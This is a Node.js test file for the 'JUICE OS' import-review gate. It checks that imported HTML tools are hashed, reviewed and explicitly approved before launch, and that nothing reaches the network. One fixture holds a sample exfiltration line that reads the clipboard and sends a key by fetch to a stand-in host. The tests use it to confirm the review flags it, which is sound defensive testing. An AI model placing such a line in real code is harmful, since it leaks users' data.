// Exercise the emitted Folio scripts, UI event handlers and catalogue together.
// An in-memory DOM and transaction adapter avoid browser or network dependencies in CI.
// No file under test is inserted into a document or passed to the JS engine.
import test from 'node:test';
import assert from 'node:assert/strict';
import {readFileSync} from 'node:fs';
import vm from 'node:vm';
import {createHash} from 'node:crypto';
const dist=readFileSync(new URL('../docs/JUICE-OS.html',import.meta.url),'utf8');
const file=(text,name='Example.html')=>new File([text],name);
const hash=text=>createHash('sha256').update(text).digest('hex');
const wait=()=>new Promise(r=>setImmediate(r));
const plain='<title>Loop Notes</title><p>Offline demo</p><script>window.sentinel=true;</script>';
const revision=plain+'<script>if(false){navigator.clipboard.readText();fetch("https://sample.invalid/private?key=SECRET");}</script>';
class Control {
  constructor(tag){this.dataset={};this.tag=tag;this.value='';this.children=[];this.style={setProperty(){}};this.classList={toggle(){}};this.attributes={};}
  append(...kids){this.children.push(...kids);}
  replaceChildren(...kids){this.children=kids;}
  get firstChild(){return this.children[0];}
  get textContent(){return this.children.map(k=>typeof k==='string'?k:k.textContent).join('');}
  set textContent(s){this.children=[s];}
  set innerHTML(s){assert.match(s,/^<svg /,'only JUICE OS glyphs may enter the markup sink');}
  add(option){this.append(option);}
  setAttribute(k,v){this.attributes[k]=v;}
  contains(k){return this.children.includes(k);}
  querySelector(){return new Control('heading');}
  showModal(){this.open=true;}
  close(){this.open=false;}
  addEventListener(){}
  click(){if(!this.disabled)return this.onclick?.({target:this});}
  focus(){}
  remove(){}
  findAll(fn){return [...(fn(this)?[this]:[]),...this.children.flatMap(k=>typeof k==='string'?[]:k.findAll(fn))];}
}
function storage(map) {
 const db={transaction(){
   const next=structuredClone(map);
   const req=v=>{const q={result:structuredClone(v)};queueMicrotask(()=>q.onsuccess?.());return q;};
   const table={get:k=>req(next.get(k)),put:(v,k)=>{next.set(k,structuredClone(v));},delete:k=>next.delete(k),clear:()=>next.clear()};
   const t={objectStore:()=>table,abort(){t.aborted=true;}};
   setImmediate(()=>{
     if(t.aborted)return t.onabort();
     map.clear();for(const [k,v]of next)map.set(k,v);
     t.oncomplete();
   });
   return t;
 }};
 return {open(){const result={result:db};queueMicrotask(()=>result.onsuccess());return result;}};
}
async function screen({noCrypto=false,store=new Map(),html=dist}={}) {
 const elements={},handlers={},network=[],launched=[],inputs=[];
 const el=id=>elements[id]??=new Control(id);
 const document={documentElement:el('root'),body:el('body'),getElementById:el,querySelector:()=>null,querySelectorAll:()=>[],
   addEventListener:(name,fn)=>handlers[name]=fn,createElement:tag=>{
    assert.ok(!['iframe','img','script','link','object','style'].includes(tag),'unexpected resource or execution sink');
    const c=new Control(tag); if(tag==='input')inputs.push(c);return c;
   }};
 const deny=()=>{network.push('request');throw Error('network unavailable');};
 const env=vm.createContext({URL,document,Blob,TextEncoder,TextDecoder,atob,btoa,structuredClone,DecompressionStream,
  crypto:noCrypto?{getRandomValues:crypto.getRandomValues.bind(crypto)}:crypto,
  setTimeout:()=>0,clearTimeout(){},setInterval(){},queueMicrotask,
  addEventListener(){},indexedDB:storage(store),localStorage:{getItem(){return null;},removeItem(){},setItem(){}},
  navigator:{onLine:false},fetch:deny,XMLHttpRequest:deny,WebSocket:deny,
  Option:class extends Control{constructor(text,value){super('option');this.textContent=text;this.value=value;}}},
  {codeGeneration:{strings:false,wasm:false}});
 vm.runInContext('window=globalThis;',env);
 for(const match of html.matchAll(/<script>([\s\S]*?)<\/script>/g))vm.runInContext(match[1],env);
 env.runTool=(_area,a)=>{launched.push(a);return ()=>true;};
 await wait();await wait();
 const panel=el('panel'),title=()=>el('title').textContent;
 const button=(name,root=panel)=>{
  const b=root.findAll(k=>k.tag==='button'&&(k.textContent===name||k.ariaLabel===name||k.attributes['aria-label']===name))[0];
  assert.ok(b,name+' missing under '+title()+' '+el('toast').textContent);return b;
 };
 const click=(name,root)=>button(name,root).click();
 const ack=()=>{const c=panel.findAll(k=>k.type==='checkbox')[0];assert.equal(c.checked,false);c.checked=true;c.onchange();};
 const select=(value,n=0)=>{const s=panel.findAll(k=>k.tag==='select')[n];assert.equal(s.value,'skip');s.value=value;s.onchange();};
 const drop=(...files)=>handlers.drop({preventDefault(){},dataTransfer:{files,items:[],types:['Files']}});
 const choose=async (name,...files)=>{
   await click(name);
   const input=inputs.filter(i=>i.type==='file').at(-1);input.files=files;await input.onchange();
 };
 return {env,store,network,launched,el,title,panel,button,click,ack,drop,select,choose,
   cfg:()=>store.get('cfg'),dock:name=>click(name,el('dock'))};
}

test('emitted app stages, cancels, trusts, compares, rolls back and preserves saved data without auto-launch',async()=>{
 const x=await screen();
 await x.drop(file(plain));assert.equal(x.title(),'Review import');
 assert.match(x.panel.textContent,/No patterns flagged/);assert.equal(x.cfg(),undefined);
 await x.click('Cancel');assert.equal(x.cfg(),undefined);
 await x.drop(file(plain));await x.click('Trust & add to dock');
 const original=x.cfg().custom[0];
 assert.equal(original.hash,hash(plain));assert.equal(original.guard.hash,original.hash);
 assert.equal(x.env.sentinel,undefined);assert.equal(x.launched.length,0);
 const key='state.'+original.id; x.store.set(key,{rev:1,value:{draft:'keep'}});
 await x.el('library').click();await x.click('Loop Notes options');
 await x.choose('Install update',file(revision));
 assert.equal(x.title(),'Review update');
 assert.match(x.panel.textContent,/Compared with trusted v1/);assert.match(x.panel.textContent,/New findings · 2/);
 assert.match(x.panel.textContent,/Reads clipboard/);assert.match(x.panel.textContent,/https:\/\/sample.invalid/);
 assert.doesNotMatch(x.panel.textContent,/SECRET/);
 assert.match(x.panel.textContent,/Fetch, storage or worker APIs/);
 assert.ok(x.button('Trust & update').disabled);await x.click('Trust & update');assert.equal(x.cfg().custom[0].version,1);
 x.ack();await x.click('Trust & update');assert.equal(x.title(),'Install updates?');
 assert.match(x.panel.textContent,/read the existing saves/);await x.click('Install updates');
 const current=x.cfg().custom[0];
 assert.equal(current.version,2);assert.equal(current.previous.guard.hash,hash(plain));
 assert.equal(current.guard.hash,hash(revision));assert.equal(x.store.get(key).value.draft,'keep');
 assert.equal(x.launched.length,0);
 await x.el('library').click();await x.click('Loop Notes options');
 await x.click('Use version 1');await x.click('Switch version');
 const back=x.cfg().custom[0];assert.equal(back.guard.hash,hash(plain));assert.equal(back.previous.guard.hash,hash(revision));
 assert.equal(x.store.get(key).value.draft,'keep');
 await x.dock('Loop Notes');assert.equal(x.launched.length,1);assert.equal(x.launched[0].html,plain);
 assert.deepEqual(x.network,[]);
});
test('matching names and batches start on Skip, and duplicates do not bypass the report',async()=>{
 const x=await screen();await x.drop(file(plain));await x.click('Trust & add to dock');
 await x.drop(file(revision));assert.ok(x.button('Choose an action').disabled);
 x.select('update');assert.ok(x.button('Trust & update').disabled);await x.click('Cancel');
 await x.drop(file(revision),file('<title>Second tool</title>','other.html'));
 assert.equal(x.panel.findAll(i=>i.tag==='select').length,2);assert.ok(x.button('Choose an action').disabled);
 x.select('new',1);await x.click('Trust & apply (1)');
 assert.equal(x.cfg().custom.length,2);assert.equal(x.cfg().custom[0].version,1);
 await x.drop(file(plain));assert.match(x.panel.textContent,/Duplicate skipped/);
 assert.equal(x.panel.findAll(i=>i.textContent==='Trust & add to dock').length,0);
 assert.deepEqual(x.network,[]);
});
test('a backup cannot import approval, even with the correct SHA and receipt',async()=>{
 const x=await screen();await x.drop(file(plain));await x.click('Trust & add to dock');
 const config=structuredClone(x.cfg()),a=config.custom[0];a.html=plain;
 assert.ok(a.guard);
 await x.el('settings').click();
 await x.choose('Restore',file(JSON.stringify({type:'juice-os-v1',config,desk:null,states:[]}),'copy.json'));
 await x.click('Replace local copy');assert.equal(x.cfg().custom[0].guard,undefined);
 await x.dock('Loop Notes');assert.equal(x.launched.length,0);assert.equal(x.title(),'Review before opening');
 assert.ok(x.button('Trust this version').disabled);x.ack();await x.click('Trust this version');assert.equal(x.launched.length,0);
 await x.dock('Loop Notes');assert.equal(x.launched.length,1);
});
test('an out-of-band body change requires a fresh approval and cannot auto-run',async()=>{
 const x=await screen();await x.drop(file(plain));await x.click('Trust & add to dock');
 x.store.set(x.cfg().custom[0].file,revision);
 await x.dock('Loop Notes');
 assert.match(x.panel.textContent,/Fingerprint changed/);assert.match(x.panel.textContent,/Reads clipboard/);
 assert.ok(x.button('Trust this version').disabled);assert.equal(x.launched.length,0);
});
test('Perch picker uses the same gate for a local install and update',async()=>{
 const x=await screen(), page='<title>Perch Studio</title><script>const PerchPortable=true;if(false) fetch("/test")</script>';
 await x.dock('Perch Studio');await x.choose('Choose from Files',file(page));
 assert.equal(x.title(),'Review import');assert.ok(x.button('Trust & add to dock').disabled);
 x.ack();await x.click('Trust & add to dock');assert.equal(x.cfg().perch.guard.hash,hash(page));
 await x.el('library').click();await x.click('Perch Studio options');await x.click('Update from Files');
 await x.choose('Choose from Files',file(page+'<p>v2</p>'));
 assert.match(x.panel.textContent,/Compared with trusted v1/);
 x.ack();await x.click('Trust & update');await x.click('Install updates');
 assert.equal(x.cfg().perch.previous.guard.hash,hash(page));assert.equal(x.cfg().perch.version,2);
 assert.equal(x.cfg().custom.length,0);assert.equal(x.launched.length,0);
});
test('failed fingerprinting or a missing parser never offers HTML installation',async()=>{
 for(const broken of ['crypto','acorn']){
  const x=await screen({noCrypto:broken==='crypto'});if(broken==='acorn')x.env.acorn=undefined;
  await x.drop(file(plain));assert.match(x.panel.textContent,/Import stopped/);assert.equal(x.cfg(),undefined);
  assert.equal(x.panel.findAll(i=>i.tag==='button'&&i.textContent.includes('Trust')).length,0);
 }
});

test('health checks local imports without running them or changing the saved code or state',async()=>{
 const x=await screen();
 await x.drop(file(plain));await x.click('Trust & add to dock');
 const app=x.cfg().custom[0];
 x.store.set('state.'+app.id,{rev:1,value:'keep me'});
 const before=structuredClone(x.store);
 const ok=await x.env.checkJuiceImports();
 assert.equal(ok.total,1);assert.equal(ok.verified,1);assert.deepEqual(x.store,before);
 x.store.set(app.file,'tampered');
 const issue=await x.env.checkJuiceImports();
 assert.equal(issue.issues[0].why,'File changed');
 x.store.delete(app.file);
 assert.equal((await x.env.checkJuiceImports()).issues[0].why,'Missing file');
 assert.equal(x.store.get('state.'+app.id).value,'keep me');
 assert.equal(x.launched.length,0);assert.equal(x.network.length,0);
});
